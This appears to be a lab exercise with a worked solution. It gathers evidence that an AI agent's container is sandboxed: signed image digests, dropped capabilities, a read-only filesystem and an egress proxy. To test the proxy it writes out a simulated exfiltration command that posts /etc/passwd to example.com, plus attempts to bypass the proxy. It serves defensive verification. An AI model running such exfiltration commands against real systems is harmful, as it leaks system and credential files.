# Prove it to the security review

The security review won't accept "trust me". Collect the evidence into
**`/root/labs/19/evidence.txt`**, and gather every item from the running system:

**Provenance**
- the signed digest (`agent-sandbox.digest`), the digest of `:1.0.0` in the registry,
  and the digest of the image `capstone-agent` is **actually running**. All three must match.
- pulling the unsigned `:latest` imposter is rejected

**Containment**, from *inside* `capstone-agent`:
- it runs as `agent`, `CapEff` and `CapBnd` are zero, and `NoNewPrivs` is 1
- writing to `/usr/bin` fails
- the model API `https://api.anthropic.com/v1/models` answers through the proxy. Without
  an API key it returns 401, and that's fine: it proves the path is open.
- a simulated exfiltration, `curl -d @/etc/passwd https://example.com/`, is stopped by
  the proxy with a 403 before a single byte leaves
- bypassing the proxy (`--noproxy '*'`) finds no route

**Audit trail**: the matching lines from `podman logs capstone-proxy`.

<details><summary>Hint</summary>

`podman inspect capstone-agent --format '{{.ImageName}}'` shows the exact reference the
container was started from (`...@sha256:...`), and
`skopeo inspect --no-tags --format '{{.Digest}}' docker://...:1.0.0` shows the registry's.

Don't be surprised that `{{.ImageDigest}}` shows a *different* digest. One local image
(one image ID) can have several manifest digests. The one you built locally is
uncompressed. The one `podman push` created is compressed, and that's the one you signed.
`podman image inspect IMAGE --format '{{.RepoDigests}}'` lists them all.

Run all the containment checks in one `podman exec capstone-agent sh -c '...'`. Wrap a
`{ ...; }` group around everything and pipe it into `tee evidence.txt`.

Try it the way an attacker would, too: `podman exec -it capstone-agent bash`, then
`unset HTTPS_PROXY https_proxy` and `curl https://example.com`. Without the proxy
variables, the internal network has nothing to offer.

</details>

<details><summary>Solution</summary>

```bash
cd /root/labs/19
R=localhost:9900/sandbox/agent-sandbox
{
  echo "== provenance"
  echo "signed digest:    $(cat agent-sandbox.digest)"
  echo "registry 1.0.0:   $(skopeo inspect --no-tags --format '{{.Digest}}' docker://$R:1.0.0)"
  echo "running image:    $(podman inspect capstone-agent --format '{{.ImageName}}')"
  podman pull -q $R:latest >/dev/null 2>&1 && echo "unsigned latest:  ACCEPTED (bad)" || echo "unsigned latest:  rejected by policy.json"

  echo "== containment (from inside capstone-agent)"
  podman exec capstone-agent sh -c '
    echo "user:       $(id -un) ($(id -u))"
    grep -E "^(CapEff|CapBnd|NoNewPrivs)" /proc/self/status
    touch /usr/bin/backdoor 2>/dev/null && echo "rootfs:     WRITABLE (bad)" || echo "rootfs:     read-only"
    echo "model API:  HTTP $(curl -s -o /dev/null -w "%{http_code}" https://api.anthropic.com/v1/models)"
    echo "exfil test: CONNECT $(curl -s -o /dev/null -w "%{http_connect}" -d @/etc/passwd https://example.com/)"
    curl -s --max-time 5 --noproxy "*" -o /dev/null https://api.anthropic.com/ && echo "bypass:     OPEN (bad)" || echo "bypass:     no route"
  '

  echo "== proxy audit trail"
  podman logs capstone-proxy 2>/dev/null | grep -E 'TCP_(TUNNEL|DENIED)' | tail -3
} | tee evidence.txt
```

</details>
